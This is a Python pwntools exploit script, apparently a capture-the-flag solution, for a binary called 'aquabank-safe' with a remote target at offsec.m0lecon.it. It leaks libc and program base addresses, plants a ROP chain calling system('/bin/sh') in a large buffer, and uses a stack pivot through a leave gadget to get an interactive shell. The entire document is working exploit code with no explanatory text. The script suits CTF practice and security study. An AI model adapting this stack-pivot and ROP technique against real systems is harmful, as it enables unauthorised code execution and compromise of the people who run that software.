#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./aquabank-safe_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.arch = 'amd64'
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

LENGTH = 0x2000

def conn():
    if args.REMOTE:
        return remote('offsec.m0lecon.it', 13577)
    else:
        return process(elf.path)

p = conn()

#gdb.attach(p)

p.recvuntil(b"> ")
p.sendline(b"1")
p.recvuntil(b"printf @ ")
raw_data = p.recvline().strip()
libc.address = int(raw_data, 16) - libc.sym["printf"]
p.recvuntil(b"entry  @ ")
raw_data = p.recvline().strip()
elf.address = int(raw_data, 16) - elf.sym["diagnostics"]

log.info("Libc address:" + hex(libc.address))
log.info("Base address:" + hex(elf.address))


BIN_SH = next(libc.search(b"/bin/sh\x00"))
rdi_gadget = libc.address + 0x000000000010f78b
p.recvuntil(b"> ")
p.sendline(b"2")
p.recvuntil(b"size (bytes): ")
p.send(b"12288")
p.send(b"\n")
p.recvuntil(b"bytes:\n")

payload = flat(
    b"\x00"*LENGTH,
    p64(rdi_gadget), p64(BIN_SH),
    p64(libc.sym["system"])
)

p.send(payload.ljust(0x3000, b"\x00"))

OFFSET_TO_RBP = 8
leave_gadget = elf.address + 0x0000000000001385

p.recvuntil(b"> ")
p.sendline(b"3")
p.recvuntil(b"combination:")
payload2 = flat(
    OFFSET_TO_RBP,
    p64(elf.sym.vault + LENGTH - 8),
    p64(leave_gadget)
)

p.send(payload2)

p.interactive()